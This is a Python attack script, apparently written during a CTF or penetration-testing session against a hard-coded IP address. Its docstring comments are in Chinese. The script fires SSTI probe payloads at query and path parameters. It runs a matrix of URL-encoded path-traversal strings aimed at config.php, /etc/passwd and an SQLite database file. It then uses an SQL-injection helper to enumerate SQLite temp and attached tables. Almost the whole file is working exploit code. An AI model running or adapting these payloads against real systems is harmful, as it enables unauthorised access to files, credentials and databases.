# -*- coding: utf-8 -*-
"""t94: 四个新方向
A) SSTI：tag / search q / 404 path 是否被模板引擎二次求值
B) 静态目录 %2e%2e 穿越（PHP built-in server 常见错配）
C) 静态文件 vs 动态页响应头差异（判断是否被 PHP 接管）
D) sqlite_temp_master / 附加库
E) /export 的 omit 注入（omit 不过滤单引号）
"""
import hashlib, re
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()

def g(path, params=None, headers=None):
    for i in range(3):
        try:
            h = dict(UA)
            if headers: h.update(headers)
            return S.get(BASE + path, params=params, headers=h, timeout=25, allow_redirects=False)
        except Exception:
            pass
    return None

print("=== C. 静态 vs 动态响应头 ===")
for p in ["/", "/assets/logo.png", "/assets/", "/robots.txt", "/sitemap.xml", "/healthz", "/nope_zzz"]:
    r = g(p)
    if r is None: print("  %-22s FAIL" % p); continue
    print("  %-22s st=%-3d len=%-7d ct=%-24s xpb=%s" % (
        p, r.status_code, len(r.content),
        r.headers.get("Content-Type", "")[:24], r.headers.get("X-Powered-By", "-")))

print("\n=== A. SSTI 探针 ===")
payloads = ["{{7*7}}", "${7*7}", "<%=7*7%>", "{7*7}", "#{7*7}", "@(7*7)",
            "{{7*'7'}}", "${{7*7}}", "{{config}}", "{{7*7}}x", "%7B%7B7*7%7D%7D",
            "{{ ''.__class__ }}", "{%print(7*7)%}", "[7*7]", "$(7*7)"]
for pl in payloads:
    r = g("/", params={"tag": pl})
    if r is None: continue
    t = r.text
    marks = []
    if "49" in t and "7*7" not in t: marks.append("FOUND-49")
    if "Fatal error" in t: marks.append("PHPERR")
    if len(r.content) not in (24898, 0) and "syntax error" not in t:
        marks.append("len=%d" % len(r.content))
    if marks:
        print("  tag=%-24r st=%d len=%d %s" % (pl, r.status_code, len(r.content), marks))
        if "FOUND-49" in marks:
            idx = t.find("49")
            print("      ctx:", t[max(0, idx-200):idx+120].replace("\n", " "))
# 404 页面回显
for pl in ["{{7*7}}", "${7*7}", "<%=7*7%>"]:
    r = g("/" + pl)
    if r is None: continue
    print("  404 echo %-12r st=%d len=%d contains49=%s contains_raw=%s" % (
        pl, r.status_code, len(r.content), "49" in r.text, pl in r.text))
# search
for pl in ["{{7*7}}", "${7*7}"]:
    r = g("/", params={"q": pl}) if False else g("/search", params={"q": pl})
    if r is None: continue
    print("  search=%-12r st=%d len=%d contains49=%s" % (pl, r.status_code, len(r.content), "49" in r.text))

print("\n=== B. 静态目录穿越 ===")
prefixes = ["/assets/", "/static/", "/img/", "/css/", "/js/", "/uploads/", "/files/", "/public/"]
travs = ["..%2f..%2fapp%2fconfig.php", "..%2f..%2f..%2fapp%2fconfig.php",
         "%2e%2e%2f%2e%2e%2fapp%2fconfig.php", "..%252f..%252fapp%252fconfig.php",
         "..%2fconfig.php", "..%2f..%2fconfig.php", "..%2f..%2fapp%2fsrc%2fconfig.php",
         "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
         "..%2f..%2f..%2ftmp%2fappdata%2fapp.db", "..%2f..%2ftmp%2fappdata%2fapp.db",
         "logo.png/../../config.php", "logo.png%2f..%2f..%2fconfig.php",
         "%00../../config.php", "logo.png%00.php"]
for pre in prefixes:
    for tr in travs:
        r = g(pre + tr)
        if r is None: continue
        if r.status_code == 200 and len(r.content) > 0 and "text/html" not in r.headers.get("Content-Type", ""):
            print("  *** %s%s -> st=%d len=%d ct=%s" % (pre, tr, r.status_code, len(r.content),
                                                        r.headers.get("Content-Type")))
        elif r.status_code == 200 and b"SQLite format 3" in r.content[:32]:
            print("  *** DB DUMP %s%s len=%d" % (pre, tr, len(r.content)))
        elif "root:x:" in r.text:
            print("  *** PASSWD %s%s" % (pre, tr))
print("  (穿越矩阵完成，无 *** 即全灭)")

print("\n=== D. sqlite 临时表 / 附加库 ===")
import sys
sys.path.insert(0, ".")
from sq import blob, scalar
for expr in ["(select group_concat(name) from sqlite_temp_master)",
             "(select group_concat(name) from pragma_database_list)",
             "(select count(*) from pragma_table_info(0x706F737473))"]:
    try:
        print("  %-60s => %r" % (expr, blob(expr)))
    except Exception as e:
        print("  %-60s => EXC %s" % (expr, e))
